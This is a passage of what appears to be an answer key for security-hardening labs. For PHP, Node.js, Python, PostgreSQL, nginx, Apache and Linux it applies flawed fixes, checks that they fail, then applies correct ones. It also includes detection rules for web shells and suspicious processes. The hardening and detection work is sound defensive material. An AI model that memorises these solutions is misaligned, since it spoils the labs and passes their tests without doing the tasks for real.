    return {}


def postgresql_row_security(lab: Lab) -> dict[str, str]:
    def sql(statements: str) -> None:
        write_file(lab, "changes.sql", statements)
        output = lab.run("psql -U postgres -v ON_ERROR_STOP=1 -f changes.sql")
        assert "ERROR:" not in output, output

    def archive(condition: str, settings: str) -> str:
        return f"""
            CREATE OR REPLACE FUNCTION archive_order(order_id INT) RETURNS VOID
            LANGUAGE sql SECURITY DEFINER SET search_path = {settings} AS $$
              INSERT INTO archived_orders SELECT * FROM orders WHERE id = order_id AND {condition};
              DELETE FROM orders WHERE id = order_id AND {condition};
            $$;
        """

    def log(name: str) -> str:
        return f"""
            CREATE OR REPLACE FUNCTION log_order() RETURNS trigger
            LANGUAGE plpgsql SECURITY DEFINER SET search_path = public, pg_temp AS $$
            BEGIN
              INSERT INTO order_log (changed_by, action, order_id)
              VALUES ({name}, TG_OP, coalesce(NEW.id, OLD.id));
              RETURN NULL;
            END $$;
        """

    # An empty setting is an error, the temporary schema comes first, the owner is logged,
    # and the right on the table outlives that on the column.
    simple = "shop_id = current_setting('app.shop', true)::int"
    own = "shop_id = nullif(current_setting('app.shop', true), '')::int"
    sql(f"""
        ALTER TABLE orders ENABLE ROW LEVEL SECURITY;
        CREATE POLICY own_shop ON orders TO app USING ({simple});
        {archive(own, "public")}
        REVOKE EXECUTE ON FUNCTION archive_order FROM PUBLIC;
        GRANT EXECUTE ON FUNCTION archive_order TO app;
        {log("current_user")}
        CREATE TRIGGER log_order AFTER INSERT OR UPDATE OR DELETE ON orders
          FOR EACH ROW EXECUTE FUNCTION log_order();
        REVOKE ALL ON order_log FROM app;
        REVOKE SELECT (card_number) ON customers FROM support;
    """)
    for objective in ("own-rows", "view", "function", "change-log", "card-numbers"):
        assert not is_met(lab, objective), objective

    # Reading is limited, but new rows are not checked.
    sql(f"""
        DROP POLICY own_shop ON orders;
        CREATE POLICY own_shop ON orders TO app USING ({own}) WITH CHECK (true);
    """)
    assert not is_met(lab, "own-rows")

    sql(f"""
        DROP POLICY own_shop ON orders;
        CREATE POLICY own_shop ON orders TO app USING ({own});
        ALTER VIEW order_totals SET (security_invoker = true);
        {archive(own, "public, pg_temp")}
        {log("session_user")}
        REVOKE SELECT ON customers FROM support;
        GRANT SELECT (id, name, email) ON customers TO support;
    """)
    return {}


def nodejs_distrustful_service(lab: Lab) -> dict[str, str]:
    def change(file: str, *changes: tuple[str, str]) -> None:
        path = f"app/{file}.mjs"
        write_file(lab, path, replace(read_file(lab, path), *changes))

    # Insisting on the algorithm is not enough: tokens also expire, and can be damaged.
    change(
        "tokens",
        (
            'if (decode(header).alg === "HS256") {',
            'if (decode(header).alg !== "HS256") return null;',
        ),
        (
            "    if (signature !== expected) return null;\n  }",
            "  if (signature !== expected) return null;",
        ),
    )
    assert not is_met(lab, "tokens")
    change(
        "tokens",
        ("const [header", "try {\n  const [header"),
        (
            "return decode(content);",
            "const result = decode(content);\n"
            "  return result.exp > Date.now() / 1000 ? result : null;\n"
            "  } catch { return null; }",
        ),
    )

    # A correct signature does not show that a message is new.
    change(
        "payments",
        ("if (header) {", "{"),
        ("exec(header)", 'exec(header ?? "")'),
        ("addToBalance, getUser", "addToBalance, getUser, rememberPayment"),
    )
    assert not is_met(lab, "payments")
    change(
        "payments",
        ("await addToBalance", "if (await rememberPayment(payment.id)) await addToBalance"),
    )
    assert not is_met(lab, "payments"), "old messages have to be refused"
    recent = 'if (Math.abs(Date.now() / 1000 - time) > 300) sendError(401, "Too old");'
    change(
        "payments",
        ("  const payment =", f"  const time = header.slice(2, 12); {recent}\n  const payment ="),
    )

    # Marking the voucher earlier makes the gap smaller, but does not close it.
    change(
        "vouchers",
        ("  await useVoucher(code);\n", ""),
        ("  await addToBalance", "  await useVoucher(code);\n  await addToBalance"),
    )
    assert not is_met(lab, "vouchers")
    change(
        "vouchers",
        (
            "await useVoucher(code);",
            'if (!(await useVoucher(code))) sendError(409, "Used before");',
        ),
    )

    # There are two ways to the common prototype.
    loop = "for (const name in changes) {"
    change("settings", (loop, f'{loop} if (name === "__proto__") continue;'))
    assert not is_met(lab, "settings")
    change("settings", (loop, f'{loop} if (name === "constructor") continue;'))

    # The size that the sender announces can be missing.
    reading = "const parts = [];"
    refuse = 'sendError(413, "Too large");'
    announced = f'if (request.headers["content-length"] > MAX_BYTES) {refuse}'
    change("body", (reading, f"{announced} {reading}"))
    assert not is_met(lab, "body-size")
    change(
        "body",
        (reading, f"{reading} let size = 0;"),
        (
            "parts.push(part);",
            f"{{ size += part.length; if (size > MAX_BYTES) {refuse} parts.push(part); }}",
        ),
    )
    time.sleep(1.5)  # The running service restarts after a change.
    assert '"balance":20' in lab.run("pay ada 20 p-1; pay ada 20 p-1; ask ada GET /me")
    return {}


def python_safe_input(lab: Lab) -> dict[str, str]:
    def start_of(file: str) -> str:
        code = read_file(lab, f"app/{file}.py")
        return code[: code.index("def run")]

    notes, greeting = start_of("notes"), start_of("greeting")
    # The path of "notes-old" also begins with that of "notes".
    write_file(
        lab,
        "app/notes.py",
        notes + "def run(name):\n"
        "    path = (NOTES / name).resolve()\n"
        "    if not str(path).startswith(str(NOTES)) or not path.is_file():\n"
        '        raise ValueError("no such note")\n'
        "    return path.read_text()\n",
    )
    assert not is_met(lab, "notes")
    write_file(
        lab,
        "app/notes.py",
        notes + "def run(name):\n"
        "    for note in NOTES.iterdir():\n"
        "        if note.name == name:\n"
        "            return note.read_text()\n"
        '    raise ValueError("no such note")\n',
    )

    # Without underscores, format() still reaches methods, and shows objects.
    code = read_file(lab, "app/greeting.py")
    forbid = '    if "__" in template:\n        return template\n    try:'
    write_file(lab, "app/greeting.py", replace(code, ("    try:", forbid)))
    assert not is_met(lab, "greeting")
    fill = 'template.replace("{user.name}", User("Sam").name).replace("{ticket}", "1042")'
    write_file(lab, "app/greeting.py", f"{greeting}def run(template):\n    return {fill}\n")

    # Without built-in functions, eval still runs code.
    code = read_file(lab, "app/calculator.py")
    limited = 'eval(expression, {"__builtins__": {}})'
    write_file(lab, "app/calculator.py", replace(code, ("eval(expression)", limited)))
    assert not is_met(lab, "calculator")
    write_file(
        lab,
        "app/calculator.py",
        """
import ast
import operator

OPERATORS = {
    ast.Add: operator.add, ast.Sub: operator.sub, ast.Mult: operator.mul, ast.Div: operator.truediv
}

def calculate(node):
    if isinstance(node, ast.Constant) and type(node.value) in (int, float):
        return node.value
    if isinstance(node, ast.UnaryOp) and isinstance(node.op, ast.USub):
        return -calculate(node.operand)
    if isinstance(node, ast.BinOp) and type(node.op) in OPERATORS:
        return OPERATORS[type(node.op)](calculate(node.left), calculate(node.right))
    raise ValueError("only numbers, + - * / and parentheses are allowed")

def run(expression):
    try:
        return calculate(ast.parse(expression, mode="eval").body)
    except (SyntaxError, ArithmeticError):
        raise ValueError("this is not a sum") from None
""",
    )
    assert "400" in lab.run("ask calculator '().__class__'")
    return {}


def edit_file(lab: Lab, path: str, *changes: tuple[str, str]) -> None:
    write_file(lab, path, replace(read_file(lab, path), *changes))


def linux_secret_storage(lab: Lab) -> dict[str, str]:
    lab.run("cd office; mkdir secrets; echo copper-lantern-42 > secrets/database")
    lab.run("cd office; echo upload-key-7731 > secrets/upload")
    for script, name, line in (
        ("report", "database", "/^PASSWORD/d"),
        ("backup", "upload", "/^\\. /d"),
    ):
        option = f's#--secret .*#--secret-file "$(dirname "$0")/../secrets/{name}"#'
        lab.run(f"cd office/scripts; sed -i '{line}; {option}' {script}.sh")
    assert "312.50" in lab.run("sh office/scripts/report.sh")
    assert not is_met(lab, "report-password"), "everybody can read the file"
    lab.run("cd office; chmod 700 secrets; chmod 600 secrets/*")
    assert not is_met(lab, "upload-key"), "the settings still contain the key"
    lab.run("cd office; sed -i /UPLOAD_KEY/d etc/environment.sh; sed -i /copper/d history.txt")
    assert not is_met(lab, "forgotten-copies"), "there is an old copy of the script"
    lab.run("rm office/public/report.sh.old")
    return {}


def linux_service_exposure(lab: Lab) -> dict[str, str]:
    lab.run("echo amber-river-9 > reports.password")
    password_file = "s#^password=.*#password_file=/home/player/reports.password#"
    lab.run(f"sed -i '{password_file}' services/reports.conf")
    apply(lab)
    assert not is_met(lab, "process-list"), "everybody can read the file"
    lab.run("chmod 600 reports.password")
    # Stopping a service is not enough, because it would come back.
    lab.run("pkill -f 'office-service.py old-share'")
    assert not is_met(lab, "forgotten-service")
    lab.run("sed -i s/enabled=yes/enabled=no/ services/old-share.conf")
    lab.run("sed -i s/0.0.0.0/127.0.0.1/ services/reports.conf")
    apply(lab)
    return {}


def nginx_virtual_hosts(lab: Lab) -> dict[str, str]:
    config = read_file(lab, "nginx.conf")
    config = config[: config.index("    # Statistics")] + "}\n"
    name = "server_name test.tea.example;"
    config = replace(config, (name, f"{name} allow 127.0.5.0/24; deny all;"))
    write_file(lab, "nginx.conf", config)
    apply(lab)
    # The unknown names, now including the statistics, lead to the test website.
    assert not is_met(lab, "old-statistics") and not is_met(lab, "unknown-names")
    default = "    server { listen 127.0.0.1:8080 default_server; return 444; }\n"
    write_file(lab, "nginx.conf", replace(config, ("    server {", f"{default}    server {{")))
    apply(lab)
    return {}


def nginx_response_headers(lab: Lab) -> dict[str, str]:
    target = "proxy_pass http://127.0.0.1:8081;"
    hide = "proxy_hide_header X-Powered-By; proxy_hide_header X-Served-By;"
    redirect = "proxy_redirect http://web-1.internal.example:8081/ /;"
    page = 'location = /error.html { internal; return 200 "Something went wrong"; }'
    lab.run("sed -i /X-Debug/d nginx.conf")
    # This page is neutral, but claims that everything is fine.
    errors = "proxy_intercept_errors on; error_page 500{} /error.html;"
    edit_file(
        lab,
        "nginx.conf",
        (target, f"{target} {hide} {redirect} {errors.format(' =200')}"),
        ("        location / {", f"        {page}\n        location / {{"),
    )
    apply(lab)
    assert not is_met(lab, "error-pages")
    edit_file(lab, "nginx.conf", (" =200", ""))
    apply(lab)
    return {}


def php_output_escaping(lab: Lab) -> dict[str, str]:
    # Removing tags damages honest input, and does not protect the attribute.
    lab.run("sed -i 's/<?= $text ?>/<?= strip_tags($text) ?>/' app/search.php")
    assert not is_met(lab, "search")
    lab.run("sed -i 's/strip_tags/htmlspecialchars/' app/search.php")

    # Escaping while storing leaves the old comments as they are.
    stored = "file_put_contents($file, json_encode($comments));"
    escape = "$comments[array_key_last($comments)] = array_map('htmlspecialchars', end($comments));"
    original = read_file(lab, "app/comments.php")
    write_file(lab, "app/comments.php", replace(original, (stored, f"{escape} {stored}")))
    assert not is_met(lab, "comments")
    write_file(
        lab,
        "app/comments.php",
        replace(
            original,
            ('<?= $comment["name"] ?>', '<?= htmlspecialchars($comment["name"]) ?>'),
            ('<?= $comment["text"] ?>', '<?= htmlspecialchars($comment["text"]) ?>'),
        ),
    )

    # Escaping does not make an address safe.
    edit_file(lab, "app/profile.php", ("<?= $website ?>", "<?= htmlspecialchars($website) ?>"))
    assert not is_met(lab, "links")
    allowed = 'preg_match("#^https?://#i", $website)'
    edit_file(lab, "app/profile.php", ('$website !== ""', allowed))
    return {}


def php_form_validation(lab: Lab) -> dict[str, str]:
    def use(quantity: str, length: str) -> None:
        code = f"""
$product = $_POST["product"] ?? null;
if (!is_string($product) || !isset(PRODUCTS[$product])) refuse("Unknown product");
$quantity = $_POST["quantity"] ?? null;
if ({quantity}) refuse("Order between 1 and 10");
$delivery = $_POST["delivery"] ?? null;
if (!is_string($delivery) || !isset(DELIVERY[$delivery])) refuse("Unknown way of delivery");
$message = $_POST["message"] ?? "";
if (!is_string($message) || {length}($message) > 100) refuse("Too long");
$total = PRODUCTS[$product] * $quantity + DELIVERY[$delivery];
"""
        start, end = original.index("$product ="), original.index('echo "<p>Thank')
        write_file(lab, "app/order.php", f"{original[:start]}{code}\n{original[end:]}")

    original = read_file(lab, "app/order.php")
    # A range alone accepts fractions, and accented letters take two bytes.
    use("!is_numeric($quantity) || $quantity < 1 || $quantity > 10", "strlen")
    assert is_met(lab, "price") and is_met(lab, "delivery")
    assert not is_met(lab, "quantity") and not is_met(lab, "message")
    options = '["options" => ["min_range" => 1, "max_range" => 10]]'
    use(f"filter_var($quantity, FILTER_VALIDATE_INT, {options}) === false", "mb_strlen")
    return {}


def nodejs_debug_endpoints(lab: Lab) -> dict[str, str]:
    lab.run("""sed -i '/"GET \\/debug"/d; /"GET \\/v1/d' app/routes.mjs""")
    assert not is_met(lab, "debug"), "the address with a slash at its end is still there"
    lab.run("""sed -i '/"GET \\/debug/d; s/, config };/ };/' app/routes.mjs""")
    assert not is_met(lab, "health"), "only the status is needed"
    lab.run("sed -i 's/, uptime: process.uptime()//' app/routes.mjs")
    lab.run("sed -i 's/, details: error.stack//' app/errors.mjs")
    assert not is_met(lab, "errors"), "the message also describes the program"
    lab.run("""sed -i 's/error: error.message }];$/error: "Internal error" }];/' app/errors.mjs""")
    assert not is_met(lab, "errors"), "messages for users have to stay"
    first = 'return [error.status, { error: "Internal error" }];'
    edit_file(lab, "app/errors.mjs", (first, "return [error.status, { error: error.message }];"))
    return {}


def nodejs_response_fields(lab: Lab) -> dict[str, str]:
    show = "({ id, name, displayName, email }) => ({ id, name, displayName, email })"
    edit_file(
        lab,
        "app/routes.mjs",
        ("const signedIn", f"const showUser = {show};\nconst signedIn"),
        ("  return signedIn(user);", "  return showUser(signedIn(user));"),
        # Removes the internal fields of today, but not those of next month.
        (
            "  return users;",
            "  return users.map(({ name, email, passwordHash, riskScore, ...rest }) => rest);",
        ),
        ("=== id);", "=== id).map(({ id, content, state }) => ({ id, content, state }));"),
    )
    assert not is_met(lab, "profile"), "the answer to a change contains the record as well"
    assert not is_met(lab, "people")
    edit_file(
        lab,
        "app/routes.mjs",
        ("  return user;", "  return showUser(user);"),
        (
            "{ name, email, passwordHash, riskScore, ...rest }) => rest",
            "{ id, displayName }) => ({ id, displayName })",
        ),
    )
    return {}


def nginx_route_rules(lab: Lab) -> dict[str, str]:
    office = "allow 127.0.5.0/24; deny all;"
    target = "proxy_pass http://127.0.0.1:8081"
    condition = (
        "            if ($request_method = POST) {\n                return 403;\n            }\n"
    )
    # Each of these is half a repair: the area without its own address, more methods in the
    # list of forbidden ones, and the slash without a rule for the direct way.
    config = replace(
        read_file(lab, "nginx.conf"),
        ("location = /admin {", "location /admin/ {"),
        ("location /private/ {", "location ^~ /private/ {"),
        ("location /api {", "location /api/ {"),
        ("($request_method = POST)", "($request_method ~ POST|PUT|PATCH)"),
    )
    write_file(lab, "nginx.conf", config)
    apply(lab)
    assert is_met(lab, "private-files")
    for objective in ("administration", "partner-interface", "read-only"):
        assert not is_met(lab, objective), objective

    condition = condition.replace("= POST", "~ POST|PUT|PATCH")
    extra = f"location = /admin {{ {office} {target}; }} location /internal/ {{ return 404; }}"
    config = replace(
        config,
        ("location /admin/ {", f"{extra}\n        location /admin/ {{"),
        (condition, f"            limit_except GET {{ {office} }}\n"),
    )
    write_file(lab, "nginx.conf", config)
    apply(lab)
    return {}


def apache_virtual_hosts(lab: Lab) -> dict[str, str]:
    alias = 'Alias "/backup/" "/srv/backup/"\n'
    intranet = '    DocumentRoot "/srv/sites/intranet"\n'
    limit = '<Location "/">\n    Require {}\n</Location>\n'
    office = limit.format("ip 127.0.5.0/24")
    # Closing one directory below the public website leaves the backups open, and unknown
    # names still lead the office to the intranet.
    config = replace(
        read_file(lab, "httpd.conf"),
        (intranet, intranet + office),
        ('    DocumentRoot "/srv/sites"\n', '    DocumentRoot "/srv/sites/public"\n'),
    )
    write_file(lab, "httpd.conf", config)
    apply(lab)
    assert is_met(lab, "office-only") and is_met(lab, "separate-files")
    assert not is_met(lab, "backups") and not is_met(lab, "unknown-names")

    host = "<VirtualHost 127.0.0.1:8080>\n"
    denied = f"{host}ServerName unknown.invalid\n{limit.format('all denied')}</VirtualHost>\n"
    config = replace(config, (alias, ""), (intranet, intranet + alias), (host, denied + host))
    write_file(lab, "httpd.conf", config)
    apply(lab)
    return {}


def php_safe_input(lab: Lab) -> dict[str, str]:
    known = '!in_array($name, ["welcome", "contact"], true)'
    refuse = '{ http_response_code(404); exit("Not found"); }'
    edit_file(lab, "app/page.php", ("include ", f"if ({known}) {refuse}\ninclude "))

    # The path of "documents-internal" also begins with that of "documents".
    path = '$path = "/home/player/documents/" . $file;\nif (!is_file($path)) {'
    real = 'realpath("/home/player/documents/" . $file)'
    check = (
        f"$path = {real};\n"
        'if ($path === false || !str_starts_with($path, "/home/player/documents")'
        " || !is_file($path)) {"
    )
    edit_file(
        lab, "app/document.php", ('$file = str_replace("../", "", $file);', ""), (path, check)
    )
    assert not is_met(lab, "documents")
    edit_file(lab, "app/document.php", ('documents")', 'documents/")'))

    # The shell is safe now, but grep still reads options and patterns.
    search = "echo shell_exec(\"grep -i '$text' /home/player/notes.txt\");"
    quoted = 'echo shell_exec("grep -i " . escapeshellarg($text) . " /home/player/notes.txt");'
    edit_file(lab, "app/notes.php", (search, quoted))
    assert not is_met(lab, "notes")
    lines = 'foreach (file("/home/player/notes.txt") as $line) {'
    literal = f"{lines} if (stripos($line, $text) !== false) echo $line; }}"
    edit_file(lab, "app/notes.php", (quoted, literal))

    # Two slashes, or a slash and a backslash, lead to another server.
    condition = 'if (!str_starts_with($to, "/"))'
    edit_file(lab, "app/leave.php", ("header(", f'{condition} $to = "/page.php";\nheader('))
    assert not is_met(lab, "redirects")
    local = "if (!preg_match('~^/[^/\\\\\\\\\\s][^\\\\\\\\\\s]*$~', $to))"
    edit_file(lab, "app/leave.php", (condition, local))
    return {}


def postgresql_schema_rights(lab: Lab) -> dict[str, str]:
    def sql(statements: str) -> None:
        write_file(lab, "changes.sql", statements)
        output = lab.run("psql -U postgres -v ON_ERROR_STOP=1 -f changes.sql")
        assert "ERROR:" not in output, output

    # The rights come from PUBLIC, so revoking them from one role has no effect. A table with
    # a copy of the phone list does not follow changes.
    sql("""
        REVOKE ALL ON SCHEMA hr FROM sales;
        REVOKE ALL ON ALL TABLES IN SCHEMA hr FROM sales;
        ALTER DEFAULT PRIVILEGES IN SCHEMA hr REVOKE SELECT ON TABLES FROM sales;
        REVOKE CREATE ON SCHEMA public FROM sales, hr;
        CREATE TABLE shared.phones AS SELECT name, phone FROM hr.staff;
        GRANT SELECT ON shared.phones TO sales;
    """)
    for objective in ("closed-schema", "future-tables", "public-schema", "phone-list"):
        assert not is_met(lab, objective), objective
    sql("""
        REVOKE ALL ON SCHEMA hr FROM PUBLIC;
        REVOKE ALL ON ALL TABLES IN SCHEMA hr FROM PUBLIC;
        GRANT USAGE ON SCHEMA hr TO hr;
        GRANT SELECT ON ALL TABLES IN SCHEMA hr TO hr;
        ALTER DEFAULT PRIVILEGES IN SCHEMA hr REVOKE SELECT ON TABLES FROM PUBLIC;
        REVOKE CREATE ON SCHEMA public FROM PUBLIC;
        DROP TABLE shared.phones;
        CREATE VIEW shared.phones AS SELECT name, phone FROM hr.staff;
        GRANT SELECT ON shared.phones TO sales;
    """)
    assert not is_met(lab, "future-tables"), "the department needs its new tables"
    sql("ALTER DEFAULT PRIVILEGES IN SCHEMA hr GRANT SELECT ON TABLES TO hr;")
    return {}


def linux_detection_rules(lab: Lab) -> dict[str, str]:
    connections = [
        ("www-data", "/usr/sbin/php-fpm8\\.2", "10\\.0\\.0\\.5", "5432"),
        ("www-data", "/usr/sbin/php-fpm8\\.2", "198\\.51\\.100\\.20", "443"),
        ("backup", "/usr/bin/ssh", "10\\.0\\.0\\.30", "22"),
        ("systemd-timesync", "/usr/lib/systemd/systemd-timesyncd", "10\\.0\\.0\\.1", "123"),
        ("_apt", "/usr/lib/apt/methods/http", "10\\.0\\.0\\.40", "80"),
    ]
    # Each rule allows too much: any command with convert, every process of root, every
    # installer below /var/tmp/deploy-, and addresses without anchors.
    loose = "\n".join(f"  {{ address = '{a}', port = '{p}' }}," for _, _, a, p in connections)
    write_file(
        lab,
        "rules.toml",
        f"""
[web-shell]
match = [{{ event = "start", parent = 'php-fpm|nginx' }}]
except = [{{ program = 'php-fpm|nginx' }}, {{ command = 'convert' }}]

[disguised-process]
match = [{{ event = "start", name = '^\\[' }}]
except = [{{ user = '^root$' }}]

[temporary-programs]
match = [{{ event = "start", program = '^(/tmp/|/var/tmp/|/dev/shm/)' }}]
except = [{{ program = '^/var/tmp/deploy-' }}]

[unknown-connections]
match = [{{ event = "connect" }}]
except = [
{loose}
]
""",
    )
    for objective in (
        "web-shell",
        "disguised-process",
        "temporary-programs",
        "unknown-connections",
    ):
        assert not is_met(lab, objective), objective

    exact = "\n".join(
        f"  {{ user = '^{u}$', program = '^{g}$', address = '^{a}$', port = '^{p}$' }},"
        for u, g, a, p in connections
    )
    file = "[\\w.-]+"
    thumbnail = (
        f"^/bin/sh -c /usr/bin/convert /var/www/uploads/{file} -resize \\d+x\\d+ "
        f"/var/www/thumbs/{file}\\Z"
    )
    write_file(
        lab,
        "rules.toml",
        f"""
[web-shell]
match = [{{ event = "start", parent = '^/usr/sbin/(php-fpm8\\.2|nginx)( \\(deleted\\))?$' }}]
except = [
  {{ program = '^/usr/sbin/php-fpm8\\.2$', command = '^php-fpm: pool www$' }},
  {{ program = '^/usr/sbin/nginx( \\(deleted\\))?$', command = '^nginx: worker process$' }},
  {{ program = '^/bin/sh$', command = '{thumbnail}' }},
]

[disguised-process]
match = [{{ event = "start", name = '^\\[' }}]
except = [{{ program = '^$', parent = '^$', ppid = '^2$' }}]

[temporary-programs]
match = [{{ event = "start", program = '^(/tmp/|/var/tmp/|/dev/shm/|/memfd:)' }}]
except = [{{ user = '^deploy$', parent = '^/usr/local/bin/deploy$', program = '^/var/tmp/deploy-\\d+/install$' }}]

[unknown-connections]
match = [{{ event = "connect" }}]
except = [
{exact}
]
""",
    )
    return {}


def nginx_upstream_tls(lab: Lab) -> dict[str, str]:
    orders = "            proxy_ssl_server_name on;\n            proxy_ssl_name $host;\n"
    verified = (
        "            proxy_ssl_verify on;\n"
        "            proxy_ssl_trusted_certificate /srv/tls/internal-ca.crt;\n"
        "            proxy_ssl_server_name on;\n"
        "            proxy_ssl_name orders.internal;\n"
    )
    # Verification without the revoked list, and a fallback that uses HTTPS without checks.
    original = read_file(lab, "nginx.conf")
    config = replace(
        original,
        (orders, verified),
        ("proxy_pass http://127.0.1.3:9080;", "proxy_pass https://127.0.1.3:9443;"),
    )
    write_file(lab, "nginx.conf", config)
    apply(lab)
    assert is_met(lab, "orders-identity")
    assert not is_met(lab, "stolen-certificate") and not is_met(lab, "stock-fallback")
    assert not is_met(lab, "payments-authority")

    crl = "            proxy_ssl_crl /srv/tls/internal.crl;\n"
    fallback = "        location @stock-without-encryption {\n            proxy_pass http://127.0.1.3:9080;\n        }\n"
    config = replace(
        original,
        (orders, verified + crl),
        ("/srv/tls/all-authorities.crt", "/srv/tls/provider-root.crt"),
        ("            error_page 502 504 = @stock-without-encryption;\n", ""),
        (fallback, ""),
    )
    write_file(lab, "nginx.conf", config)
    apply(lab)
    return {}


def nginx_proxy_isolation(lab: Lab) -> dict[str, str]:
    pictures = (
        "        location ~ ^/pictures/(?<partner>[^/]+)/(?<file>.*)$ {\n"
        '            if ($partner = "127.0.0.1:8083") {\n'
        "                return 403;\n"
        "            }\n"
        "            proxy_pass http://$partner/$file;\n"
        "        }\n"
    )
    branch = "[a-z0-9.:-]+"
    api = "            proxy_pass http://127.0.0.1:8081$uri$is_args$args;\n"
    # A wider list of forbidden addresses, a hidden header that nginx still follows, names
    # of letters only, and a refusal of line breaks that end in \r\n.
    original = read_file(lab, "nginx.conf")
    config = replace(
        original,
        ('if ($partner = "127.0.0.1:8083")', 'if ($partner ~ "^127\\.")'),
        (
            "            proxy_pass http://$partner/$file;\n",
            "            proxy_hide_header X-Accel-Redirect;\n            proxy_pass http://$partner/$file;\n",
        ),
        (branch, "[a-z]+"),
        (
            api,
            '            if ($uri ~ "\\r\\n") {\n                return 400;\n            }\n'
            + api,
        ),
    )
    write_file(lab, "nginx.conf", config)
    apply(lab)
    for objective in ("pictures", "partner-headers", "branches", "injection"):
        assert not is_met(lab, objective), objective

    partners = (
        "        location ~ ^/pictures/(?<partner>leaf\\.example|pottery\\.example)/(?<file>.*)$ {\n"
        "            proxy_ignore_headers X-Accel-Redirect X-Accel-Expires X-Accel-Limit-Rate\n"
        "                                 X-Accel-Buffering X-Accel-Charset;\n"
        "            proxy_pass http://$partner/$file;\n"
        "        }\n"
        "        location /pictures/ {\n            return 404;\n        }\n"
    )
    config = replace(
        original,
        (pictures, partners),
        (branch, "north|south"),
        (api, "            proxy_pass http://127.0.0.1:8081;\n"),
    )
    write_file(lab, "nginx.conf", config)
    apply(lab)
    return {}


def apache_rewrite_rules(lab: Lab) -> dict[str, str]:
    files = ('"^/publications(.*)$" "/srv/archive/publications$1"',)
    catalog = '"^/catalog(.*)$" "http://127.0.0.1:8081$1"'
    search = ('&scope=internal" [PT]', '&scope=public" [PT]')
    office = 'RewriteCond "%{REMOTE_ADDR}" "!^127.0.5."\nRewriteRule "^/office/" - [F]\n'
    # Escaped dots, slashes only in the patterns, and [B] without closing the program.
    original = read_file(lab, "httpd.conf")
    config = replace(
        original,
        ('"!^127.0.5."', '"!^127\\.0\\.5\\."'),
        ('"^/publications(.*)$"', '"^/publications/(.*)$"'),
        ('"^/catalog(.*)$"', '"^/catalog/(.*)$"'),
        (search[0], search[0].replace("[PT]", "[B,PT]")),
        (search[1], search[1].replace("[PT]", "[B,PT]")),
    )
    write_file(lab, "httpd.conf", config)
    apply(lab)
    for objective in ("files", "office", "catalog", "search"):
        assert not is_met(lab, objective), objective

    config = replace(
        original,
        ("RewriteEngine On\n", 'RewriteEngine On\n\nRewriteRule "^/cgi-bin/" - [F]\n'),
        (office, '<Directory "/srv/site/office">\n    Require ip 127.0.5.0/24\n</Directory>\n'),
        (files[0], '"^/publications/(.*)$" "/srv/archive/publications/$1"'),
        (catalog, '"^/catalog/(.*)$" "http://127.0.0.1:8081/$1"'),
        (search[0], search[0].replace("[PT]", "[B,PT]")),
        (search[1], search[1].replace("[PT]", "[B,PT]")),
    )
    write_file(lab, "httpd.conf", config)
    apply(lab)
    return {}


def php_dynamic_code(lab: Lab) -> dict[str, str]:
    refuse = 'http_response_code(400); exit("Not allowed\\n");'

    # A longer list of forbidden functions still misses others, and capitals.
    denied = '["system", "exec", "passthru", "shell_exec", "eval"]'
    more = '["system", "exec", "passthru", "shell_exec", "eval", "readfile", "file_get_contents", "show_source", "phpinfo", "popen"]'
    edit_file(lab, "app/format.php", (denied, more))
    assert not is_met(lab, "functions")
    forms = (
        '$forms = ["strtoupper" => strtoupper(...), "strtolower" => strtolower(...), '
        '"ucwords" => ucwords(...), "strrev" => strrev(...)];\n'
        f"if (!is_string($as) || !isset($forms[$as]) || !is_string($text)) {{ {refuse} }}\n"
        "header("
    )
    edit_file(
        lab,
        "app/format.php",
        (f"if (in_array($as, {more}, true))", "if (false)"),
        ("header(", forms),
        ("echo $as($text)", "echo $forms[$as]($text)"),
    )

    # Class names do not depend on capitals.
    building = (
        '$class = ucfirst($_GET["format"] ?? "csv") . "Export";\nif (!class_exists($class)) {'
    )
    edit_file(
        lab,
        "app/export.php",
        (
            "if (!class_exists($class)) {",
            'if (!class_exists($class) || $class === "BackupExport") {',
        ),
    )
    assert not is_met(lab, "classes")
    mapped = (
        '$classes = ["csv" => CsvExport::class, "json" => JsonExport::class];\n'
        '$format = $_GET["format"] ?? "csv";\n'
        "if (!is_string($format) || !isset($classes[$format])) {"
    )
    edit_file(
        lab,
        "app/export.php",
        (
            building.replace(
                "!class_exists($class)) {", '!class_exists($class) || $class === "BackupExport") {'
            ),
            mapped,
        ),
        ("new $class($orders)", "new $classes[$format]($orders)"),
    )

    # Without quotes, eval still sorts by any field.
    evaluated = "$compare = eval("
    edit_file(lab, "app/sort.php", (evaluated, '$by = str_replace("\'", "", $by);\n' + evaluated))
    assert not is_met(lab, "code")
    edit_file(
        lab,
        "app/sort.php",
        (
            '$by = str_replace("\'", "", $by);\n',
            f'if (!in_array($by, ["name", "price"], true)) {{ {refuse} }}\n',
        ),
        (
            "$compare = eval(\"return fn (\\$a, \\$b) => \\$a['$by'] <=> \\$b['$by'];\");",
            "$compare = fn ($a, $b) => $a[$by] <=> $b[$by];",
        ),
    )

    # Only two variables, but any value, including HTML.
    edit_file(
        lab,
        "app/preview.php",
        ("extract($_GET);", 'extract(array_intersect_key($_GET, ["color" => 1, "size" => 1]));'),
    )
    assert not is_met(lab, "variables")
    choices = (
        '$color = $_GET["color"] ?? "green";\n$size = $_GET["size"] ?? "14";\n'
        'if (!in_array($color, ["green", "red", "black"], true) || !is_string($size) '
        f"|| !ctype_digit($size) || $size < 10 || $size > 24) {{ {refuse} }}\n"
    )
    edit_file(
        lab,
        "app/preview.php",
        ('$color = "green";\n$size = 14;\n', ""),
        ('extract(array_intersect_key($_GET, ["color" => 1, "size" => 1]));', choices),
    )
    return {}


def nodejs_signed_state(lab: Lab) -> dict[str, str]:
    # Remembering the text of a state misses the same state written in another way, and a
    # cost that stays in the state is readable.
    write_file(
        lab,
        "app/state.mjs",
        """\
import { createHmac, timingSafeEqual } from "node:crypto";
import { MAX_AGE_SECONDS, STATE_SECRET } from "./config.mjs";
import { sendError } from "./errors.mjs";

const sign = (data) => createHmac("sha256", STATE_SECRET).update(data).digest();

export function seal(purpose, user, content) {
  const state = { purpose, user, time: Date.now(), content };
  const data = Buffer.from(JSON.stringify(state)).toString("base64url");
  return `${data}.${sign(data).toString("base64url")}`;
}

export function open(purpose, user, text) {
  const [data, signature, ...rest] = String(text).split(".");
  const received = Buffer.from(signature ?? "", "base64url");
  const expected = sign(data);
  if (rest.length || received.length !== expected.length || !timingSafeEqual(received, expected)) {
    sendError(400, "The state is not valid");
  }
  const state = JSON.parse(Buffer.from(data, "base64url").toString());
